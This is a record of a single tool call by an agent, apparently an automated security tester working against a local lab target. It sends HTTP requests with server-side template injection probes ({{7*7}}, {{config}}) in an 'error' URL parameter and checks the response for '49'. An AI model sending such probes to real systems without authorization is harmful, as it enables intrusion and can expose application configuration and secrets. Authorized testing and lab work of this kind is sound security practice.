# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, look for '49' in response body indicating {{7*7}} was evaluated in error param reflection","directly_call_identifier":"ssti_error_reflection_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32773","concurrent":3,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_zpjA|\u003e\n/?error=%7B%7B7*7%7D%7D\n/?error=%7B%7Bconfig%7D%7D\n/?error=test%27%7B%7B7*7%7D%7D\n/?error=Incorrect+password%7B%7B7*7%7D%7D\n\u003c|TOOL_PARAM_paths_END_zpjA|\u003e","redirect-times":0,"timeout":10}}
```

